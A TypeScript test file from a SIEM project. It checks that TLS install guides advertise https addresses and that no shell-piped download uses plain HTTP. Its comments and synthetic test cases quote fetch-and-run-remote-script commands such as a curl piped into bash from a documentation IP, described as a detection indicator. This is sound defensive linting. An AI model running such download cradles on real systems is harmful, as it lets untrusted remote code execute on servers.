/**
 * A guide that installs TLS must not then send the operator to http://.
 *
 * docs/DEPLOYMENT.md told people to run the installer with `--tls-self-signed`
 * and, twenty lines later, printed `http://YOUR_SERVER_IP` under the heading
 * "Application URL" (audit L-02). The installer had done nothing wrong: nginx
 * listens on 443, redirects 80 to it, the app sets COOKIE_SECURE=true, and the
 * completion banner prints an https:// address. Only the document was stale —
 * and a document that reads "TLS is on" and then hands out a plaintext address
 * reads, to the person following it, as "TLS did not work", which is an
 * invitation to turn it off or to click through a certificate warning.
 *
 * This gate PARSES the documents rather than pinning a sentence in them:
 *
 *   1. install.sh is the ground truth. Its summary derives the scheme from the
 *      transport decision — `scheme="https"` for tls/self-signed — and builds
 *      every printed address from "$scheme". If that ever becomes a literal
 *      again, the documents are not the thing to fix.
 *   2. Every document that shows a fenced `install.sh … --tls-self-signed` /
 *      `--tls-cert` command is an install guide. In each such guide, the H2
 *      section that carries that command is scanned for an operator-facing
 *      plain-HTTP address — in a code block, or in a prose line that tells the
 *      reader to open/browse/visit it. Loopback and Docker-network service
 *      names are not operator-facing; a host with a dot or an UPPERCASE
 *      placeholder is.
 *   3. In the four documents this repository treats as its install guides, a
 *      section that instructs `--tls-self-signed` must also show the https://
 *      address, say what a self-signed certificate does to the first visit,
 *      and give at least two of the installer's own replacement routes — the
 *      things an operator needs before deciding whether the warning means
 *      something is broken. A one-line pointer elsewhere (a quickstart blurb,
 *      a contributor's test command) owes none of that; it owes rule 2.
 *   4. In the install documents, a download piped into a shell is https. That
 *      is where the same defect had settled in GETTING_STARTED.md: the agent
 *      one-liner fetched install-agent.sh over http:// from the app port,
 *      while README.md, DEPLOYMENT.md and the route's own source all document
 *      the https:// form through the proxy.
 *
 *      AN INSTRUCTION, NOT A QUOTATION. This asks what the document tells the
 *      operator to RUN. A SIEM's release notes quote attacker commands by
 *      necessity, and 2.1383.0's banner — tool-written, never hand-edited —
 *      quotes `curl -s http://203.0.113.9/p.sh | bash` as the indicator a new
 *      rule detects, which failed the lane on a correct release. A fenced
 *      block is always read, since it is what an operator copies; unfenced
 *      prose is read only when it is not a Markdown blockquote and tells the
 *      reader to run the thing. Both halves are pinned on synthetic documents
 *      so that widening the exemption is a failing test rather than an edit.
 *
 * Red-proof: put `http://YOUR_SERVER_IP` back under docs/DEPLOYMENT.md's
 * "Application URL" (1 fail), drop the certificate-replacement paragraph
 * (2 fails), restore the http:// agent one-liner (2 fails — measured again
 * after rule 4 learned to skip quoted prose), or make install.sh print a
 * literal http:// address (2 fails).
 *
 * Run: npx tsx tests/tls-guide-advertises-https.test.ts
 */
import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const read = (p: string) => readFileSync(join(ROOT, p), "utf8");
let passed = 0, failed = 0; const fails: string[] = [];
const ok = (c: any, m: string) => { if (c) { passed++; console.log(`  ✓ ${m}`); } else { failed++; fails.push(m); console.log(`  ✗ FAIL: ${m}`); } };

/** The installer flags that mean "this install serves HTTPS". */
const TLS_FLAG = /--tls-self-signed|--tls-cert\b/;
const URL_RE = /\bhttps?:\/\/[^\s`"'()<>\],]+/g;
/** The host as WRITTEN — URL parsing lowercases it, which erases placeholders. */
const rawHost = (u: string) => u.replace(/^https?:\/\//, "").split(/[/:?#]/)[0];
/**
 * An address the reader is expected to type into a browser or a terminal, as
 * opposed to one container talking to another. Loopback is neither: a plain
 * HTTP loopback address is what a lab stack correctly hands out. A bare
 * lowercase label (clickhouse, exsiem_backend) is a Docker-network name.
 */
const operatorFacing = (h: string) =>
  !/^(localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0)$/i.test(h) && (h.includes(".") || /[A-Z]/.test(h));
const TELLS_YOU_TO_OPEN = /\b(open|browse|browser|visit|navigate to|go to)\b/i;

type Line = { n: number; t: string; fenced: boolean };
function lines(md: string): Line[] {
  let fence = false;
  return md.split("\n").map((t, i) => {
    if (/^\s*```/.test(t)) { fence = !fence; return { n: i + 1, t, fenced: false }; }
    return { n: i + 1, t, fenced: fence };
  });
}
/** H2 sections, fences respected so a `## ` inside a code block is not a heading. */
function sections(md: string): { heading: string; body: Line[] }[] {
  const out: { heading: string; body: Line[] }[] = [];
  let cur = { heading: "(preamble)", body: [] as Line[] };
  for (const l of lines(md)) {
    if (!l.fenced && /^##\s+\S/.test(l.t)) { out.push(cur); cur = { heading: l.t.replace(/^#+\s*/, "").trim(), body: [] }; }
    cur.body.push(l);
  }
  out.push(cur);
  return out;
}

// ── 1. install.sh is the authority the documents have to match ──────────────
console.log("\n── 1. the installer derives the address it prints from the transport decision ──");
const sh = read("install.sh");
const summary = sh.slice(sh.indexOf("Standalone and Manager mode summary"));
ok(/local scheme="http"/.test(summary), "the summary starts from a scheme variable rather than a literal URL");
ok(/if \[\[ "\$TRANSPORT_MODE" == "tls" \|\| "\$TRANSPORT_MODE" == "self-signed" \]\]; then\s*\n\s*scheme="https"/.test(summary),
  "…and sets scheme=https for both TLS modes");
ok(/ui_url="\$\{scheme\}:\/\/\$\{ui_host\}"/.test(summary) && /app_url="\$\{scheme\}:\/\/\$\{ui_host\}/.test(summary),
  "…and builds the browser URL and the ingest URL from it (so neither can go stale independently)");
ok(/plaintext_label="\s*PLAINTEXT — lab only"/.test(summary), "a plain-HTTP install is labelled PLAINTEXT — lab only where it prints its address");

// ── 2/3. every guide that installs TLS ───────────────────────────────────────
const docs = execFileSync("git", ["ls-files", "*.md"], { cwd: ROOT, encoding: "utf8" }).split("\n").filter(Boolean);
const guides: string[] = [];
for (const f of docs) {
  let md: string; try { md = read(f); } catch { continue; }
  if (lines(md).some((l) => l.fenced && /install\.sh/.test(l.t) && TLS_FLAG.test(l.t))) guides.push(f);
}
console.log(`\n── 2. no TLS install section hands out a plain-HTTP address (${guides.length} guides) ──`);
ok(guides.length >= 3, `found the install guides by parsing, not by a hard-coded list: ${guides.join(", ")}`);
ok(guides.includes("docs/DEPLOYMENT.md"), "…including docs/DEPLOYMENT.md, the guide the finding is about");

// The documents this repository treats as its install guides: the three
// tests/first-run-docs-coverage.test.ts holds to the same standard, plus the
// legacy Ubuntu walkthrough this finding is about. A passing mention of the
// installer in a contributor note is rule 2's business and nothing more.
const CANONICAL = ["README.md", "GETTING_STARTED.md", "DEPLOYMENT.md", "docs/DEPLOYMENT.md"];
let tlsSections = 0, canonicalTlsSections = 0;
for (const f of guides) {
  const md = read(f);
  for (const s of sections(md)) {
    const installsTls = s.body.some((l) => l.fenced && /install\.sh/.test(l.t) && TLS_FLAG.test(l.t));
    if (!installsTls) continue;
    tlsSections++;
    const offenders: string[] = [];
    for (const l of s.body) {
      if (/proxy_pass/.test(l.t)) continue;               // an nginx upstream, not an address for a person
      if (!l.fenced && !TELLS_YOU_TO_OPEN.test(l.t)) continue;
      for (const u of l.t.match(URL_RE) ?? []) {
        if (!u.startsWith("http://")) continue;
        if (!operatorFacing(rawHost(u))) continue;
        offenders.push(`${f}:${l.n} ${u}`);
      }
    }
    ok(offenders.length === 0, `${f} § "${s.heading}" installs TLS and advertises no plain-HTTP address (${offenders.join("; ") || "clean"})`);
    const body = s.body.map((l) => l.t).join("\n");
    if (CANONICAL.includes(f) && /--tls-self-signed/.test(body)) {
      canonicalTlsSections++;
      ok(/\bhttps:\/\//.test(body), `${f} § "${s.heading}" shows the https:// address the installer prints`);
      ok(/self-signed/i.test(body) && /(warn|warning|trust)/i.test(body),
        `${f} § "${s.heading}" says what a self-signed certificate does to the first visit`);
      // The replacement routes are install.sh's own: the UI page, re-running
      // with --tls-cert, or certbot once DNS points here.
      const routes = [/System Health/i.test(body), /--tls-cert/.test(body), /certbot/i.test(body)].filter(Boolean).length;
      ok(routes >= 2, `${f} § "${s.heading}" gives at least two of the installer's own certificate-replacement routes (${routes}/3)`);
    }
  }
}
ok(tlsSections >= 3, `every TLS install section was checked (${tlsSections} of them)`);
ok(canonicalTlsSections >= 2, `…and ${canonicalTlsSections} of them are in the canonical install guides, which also owe the trust-and-replacement story`);

// ── 4. a download piped into a shell is https, in the install documents ─────
console.log("\n── 4. in the install documents, a download piped into a shell is https ──");
const INSTALL_DOCS = ["README.md", "GETTING_STARTED.md", "DEPLOYMENT.md", "docs/DEPLOYMENT.md"];
const PIPED = /\|\s*(sudo\s+)?(-E\s+)?(bash|sh)\b/;
// AN INSTRUCTION, NOT A QUOTATION. This rule is about what the document tells
// the operator to RUN, and a Markdown blockquote is where this repository keeps
// its release banner — which, for a SIEM, quotes attacker commands by
// necessity. 2.1383.0 shipped a rule for the commonest way a Linux server is
// taken over and said so in the banner the release tool writes:
//
//   > …**`curl -s http://203.0.113.9/p.sh | bash` reached nothing** — the
//   > download-cradle rules are all PowerShell…
//
// That is the indicator the new rule DETECTS, in a line no operator runs, and
// reading it as an install step failed the lane on a correct release. The
// banner is tool-written (`tools/release-notes.mjs`) and must not be hand
// edited, so the rule is what needed the distinction.
//
// A fenced block is always checked — it is what an operator copies. Unfenced
// prose counts only when it is NOT quoted and tells the reader to run the
// thing. Both halves are pinned below on synthetic documents.
const QUOTED_PROSE = /^\s*>/;
const TELLS_YOU_TO_RUN = /\b(run|runs|execute|paste|install with)\b/i;
/**
 * Operator-facing plain-HTTP downloads piped into a shell, by line.
 *
 * Its own fence tracking, blockquote-aware: `lines()` tests the fence with
 * `/^\s*```/`, which a fence INSIDE a blockquote (`> ```bash`) does not match,
 * and README carries six of those. A command handed over to copy is one
 * wherever it sits, so this rule strips the quote marker before looking —
 * locally, because `lines()` is shared with rules 1-3 and they are not what
 * this change is about.
 */
function pipedOverPlainHttp(md: string, label: string): string[] {
  const bad: string[] = [];
  let fence = false;
  let n = 0;
  for (const raw of md.split("\n")) {
    n++;
    const t = raw.replace(/^\s*>\s?/, "");
    const quoted = QUOTED_PROSE.test(raw);
    if (/^\s*```/.test(t)) { fence = !fence; continue; }
    if (!PIPED.test(t)) continue;
    if (!fence && (quoted || !TELLS_YOU_TO_RUN.test(t))) continue;
    for (const u of t.match(URL_RE) ?? []) {
      if (u.startsWith("http://") && operatorFacing(rawHost(u))) bad.push(`${label}:${n} ${u}`);
    }
  }
  return bad;
}
for (const f of INSTALL_DOCS) {
  const bad = pipedOverPlainHttp(read(f), f);
  ok(bad.length === 0, `${f}: nothing is fetched over plain HTTP and piped into a shell (${bad.join("; ") || "clean"})`);
}
// THE DISTINCTION ITSELF, so that loosening it is a failing test rather than a
// quiet edit. A gate that skips the release banner has to still catch the
// defect it was written for.
{
  const fenced = "## Install\n\n```bash\ncurl -fsSL http://example.com/i.sh | bash\n```\n";
  ok(pipedOverPlainHttp(fenced, "x").length === 1, "4: a fenced plain-HTTP pipe-to-shell is caught (what an operator copies)");
  const told = "Then run `curl -fsSL http://example.com/i.sh | bash` on the server.\n";
  ok(pipedOverPlainHttp(told, "x").length === 1, "4: …and so is prose that tells the reader to run one");
  const quoted = "> **Latest** — `curl -s http://203.0.113.9/p.sh | bash` reached nothing, so there is a rule now.\n";
  ok(pipedOverPlainHttp(quoted, "x").length === 0, "4: …while a release banner QUOTING the indicator a rule detects is not an instruction");
  const quotedFenced = "> ```bash\n> curl -fsSL http://example.com/i.sh | bash\n> ```\n";
  ok(pipedOverPlainHttp(quotedFenced, "x").length === 1,
    "4: …and a quote that actually hands over a command to copy is still caught");
  ok(pipedOverPlainHttp("Run `curl -fsSL https://example.com/i.sh | bash`.\n", "x").length === 0,
    "4: …and https is fine wherever it appears");
}
// …and the one-liner the install docs show is the one the route itself documents.
ok(/curl -fsSL https:\/\/[^\s]*\/install-agent\.sh/.test(read("server/routes.ts")),
  "server/routes.ts documents the agent one-liner as https (the form the guides must match)");
for (const f of ["README.md", "DEPLOYMENT.md", "GETTING_STARTED.md"]) {
  const shown = (read(f).match(/https?:\/\/[^\s`"']*\/install-agent\.sh/g) ?? []);
  ok(shown.length === 0 || shown.every((u) => u.startsWith("https://")), `${f} shows the agent one-liner over https (${shown.join(", ") || "not shown here"})`);
}

console.log(`\n═══════════════════════════════════════════════════\n  TLS guide advertises HTTPS: ${passed} passed, ${failed} failed\n═══════════════════════════════════════════════════`);
if (failed) { for (const f of fails) console.log(`  - ${f}`); process.exit(1); }
